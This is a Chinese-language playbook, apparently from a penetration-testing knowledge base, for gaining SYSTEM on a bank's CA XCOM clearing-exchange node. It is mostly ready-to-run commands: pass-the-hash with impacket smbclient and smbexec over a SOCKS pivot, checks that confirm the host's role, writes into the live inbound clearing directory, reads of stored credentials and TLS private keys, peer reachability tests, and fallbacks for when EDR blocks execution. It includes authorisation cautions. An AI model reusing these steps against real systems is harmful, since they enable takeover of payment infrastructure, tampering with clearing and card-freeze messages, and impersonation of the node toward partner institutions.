# CA XCOM 交换节点：PtH + impacket smbexec → SYSTEM 完整控制

> 已在单一真实目标上验证：以域管理员的 NT 哈希 PtH，经 SMB 服务执行取得 NT AUTHORITY\SYSTEM，
> 并确认该主机是生产清算/文件交换的 CA XCOM 节点。
> 复用时替换 `<HOST>` / `<DOMAIN>` / `<admin_user>` / `<NT_HASH>` / `<PEER_IP>`。

## 0. 适用面

- Windows 主机运行 CA XCOM Data Transport（`xcomdsrv`，LocalSystem，守护 `xcomd.exe`），
  监听 8044/8045，工作目录常见 `C:\xcom\`（`recibe` 入向 / `send|out` 出向），
  配置目录 `C:\Program Files\CA\XCOM\Config\`（`xcom.glb`、`configssl.cnf`），
  证书目录 `C:\Program Files\CA\XCOM\Ssl\`（`private\clientkey.pem`、`serverkey.pem`、`certs`、`index.txt`）。
- 这类节点通常是行内与卡组织/清算方之间的交换网关，一旦拿到 SYSTEM，
  等价于拿到该通道的「发报权 + 收报可见权 + 身份密钥」。

## 1. 前置条件

1. 一个对目标主机有管理权限（Domain Admin 或本地管理员 RID500）账号的 **NT 哈希**
   （来源可以是 secretsdump/DCSync，也可以是本地 SAM）。
2. 目标 `TCP/445` 可达：直连，或经 SOCKS/端口转发（本环境为 suo5 SOCKS5 + 自建 forwarder，
   把内网 445 映射到 `127.0.0.x:445`）。
3. 目标允许 NTLM 认证（强制 Kerberos-only 时此路不通）。**SMB signing 不阻断 PtH。**

## 2. 认证与共享确认（第一判据）

```bash
smbclient.py -hashes :<NT_HASH> -no-pass '<DOMAIN>/<admin_user>@<HOST_OR_127.0.0.x>'
# 交互内：
shares
```

期望：出现 `ADMIN$`、`C$`，以及 `xcom`（DIsk）等应用共享。
只有 `SYSVOL`/`NETLOGON` 说明权限不够；`STATUS_ACCESS_DENIED` 说明哈希对应账号非管理员。

## 3. 远程服务执行取 SYSTEM（核心判据）

```bash
printf 'whoami\nexit\n' | smbexec.py -mode SHARE \
  -service-name <UNIQUE_SVC_NAME> \
  -hashes :<NT_HASH> -no-pass '<DOMAIN>/<admin_user>@<HOST_OR_127.0.0.x>'
```

期望回显：

```
nt authority\system
```

说明：`smbexec` 通过 SCM 创建并启动一个临时服务来执行命令，服务默认以 LocalSystem 运行，
因此**不需要明文口令、不需要交互登录**，一次 PtH 即得 SYSTEM。

收尾纪律：

```bash
sc query <UNIQUE_SVC_NAME>     # 确认 smbexec 已自行清理
sc delete <UNIQUE_SVC_NAME>    # 若残留则删除
```

服务名每次换新的，避免 `ERROR_SERVICE_ALREADY_EXISTS`。

## 4. 确认目标主机与角色（第二、三判据）

```cmd
wmic os get Caption,Version,CSName
whoami /all
sc query xcomdsrv
netstat -ano | findstr ":8045 :8044"
tasklist /svc | findstr /i xcom
```

判据组合：

- OS/主机名与预期一致（否则是转发串接错了主机，先停下核对）；
- `xcomdsrv` 为 `RUNNING`、`SERVICE_START_NAME` 为 `LocalSystem`、路径 `C:\Program Files\CA\XCOM\xcomd.exe`；
- `0.0.0.0:8045` / `8044` 为 `LISTENING`，PID 可由 `tasklist` 对上 xcom 进程。

满足即说明本机是 XCOM 交换节点，SYSTEM = 该节点全权。

## 5. 写入能力：实时入向交换目录（只做 marker）

```cmd
echo MARKER-TEST > C:\xcom\recibe\zz_artex_marker.txt
dir C:\xcom\recibe\zz_artex_marker.txt
del C:\xcom\recibe\zz_artex_marker.txt
dir C:\xcom\recibe\zz_artex_marker.txt
```

判据：写入后 `dir` 显示非 0 字节（例如 14 字节），删除后该文件消失。

影响判断：`recibe` 是**活跃**的交易交换区（文件时间戳为当日、数量持续变化）。
可写意味着能够投放/替换报文，直接干预清算、催收与卡冻结/解冻指令。

> **红线：验证写权限只写自造 marker，绝不覆盖、替换或删除真实业务报文。**
> 确需验证「实时消费」时，先与授权方确认，并用明显无业务意义的文件名。

## 6. 节点凭据与 TLS 私钥（只读）

```cmd
type "C:\Program Files\CA\XCOM\Config\xcom.glb"
type "C:\Program Files\CA\XCOM\Config\configssl.cnf"
dir  "C:\Program Files\CA\XCOM\Ssl"
dir  "C:\Program Files\CA\XCOM\Ssl\private"
```

关键字段：

- `FILE_ACCESS_USERNAME=<svc_user>`、`FILE_ACCESS_PASSWORD.ENCRYPTED=...`（密文，只记录可读性）；
- `PORT=8044`、对端/本端监听参数；
- `ssl\private\clientkey.pem`、`serverkey.pem`、`certs`、`index.txt` 存在且 SYSTEM 可读
  → 可离线解密该节点流量或冒充该节点发起 TLS 交换。

私钥属于极敏感材料：验证「可读」即可，**不要外传、不要落库原文**。

## 7. 对外连通性（下一跳评估）

```powershell
powershell -c "$c=New-Object Net.Sockets.TcpClient; $t=$c.ConnectAsync('<PEER_IP>',8045); $t.Wait(5000); $c.Connected"
```

回显 `True` 表示该节点可直连对端机构端点（本例 8045/TLS），
即从本节点具备向对端发起交换的网络位置。**实际发报需另行授权评估，默认不做。**

## 8. 影响

1. 该节点 SYSTEM 权限 → 交换服务可停止/重启/改配置，调度与传输全可控；
2. 可读写实时交换目录 → 清算与卡冻结指令的完整性与机密性同时失守（PAN 级数据）；
3. 节点 TLS 私钥可读 → 可冒充该节点与对端机构建立可信通道；
4. 从该节点可直达对端端点 → 从「行内一台主机」升级为「支付通道入口」。

## 9. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| `STATUS_ACCESS_DENIED`（列共享即失败） | 哈希对应账号在该主机无管理权 | 先做阴性对照（普通域账号应同样被拒），换 DA / 本地管理员哈希 |
| `STATUS_LOGON_FAILURE` | 哈希与用户名/域不匹配；`-hashes` 冒号写法错 | 用 `-hashes :<NT>`（LM 留空），域写域 FQDN 的短名 |
| smbexec 无回显 / 服务创建后立刻退出 | AV/EDR 拦截服务二进制，或 SCM 写入被拒 | 改试 `wmiexec.py`、`atexec.py`，或 `smbexec -mode SERVER` |
| `Connection refused / timeout` | 445 不可达 | 走 SOCKS / 端口转发，impacket 用 `-target-ip` 指定真实 IP |
| 执行成功但 whoami 不是 SYSTEM | 落到了错误主机（转发串写错）或服务被降权运行 | 先 `wmic os get CSName` 核对主机再继续 |
| `ERROR_SERVICE_ALREADY_EXISTS` | 服务名与残留冲突 | 换新服务名，或 `sc delete <旧名>` |
| 读取配置报拒绝访问 | 当前身份非 SYSTEM/管理员 | 确认走的是 smbexec 的 SYSTEM 会话，而不是普通用户 shell |

## 10. 与相邻条目的关系

- `xcom-file-exchange-share-smb-pth-config-and-clearing-message`（info-leak）：
  仅用 `smbclient` 只读挂载 `\\<HOST>\xcom` 读配置与报文；本条目在其基础上补「代码执行 + 节点控制」。
- 通用的「本地管理员哈希复用 → smbclient PtH」条目：那步只证明能读共享；
  本条的关键增量是 **smbexec 取 SYSTEM** 与 **XCOM 节点角色/密钥/对端连通性** 的判据组合。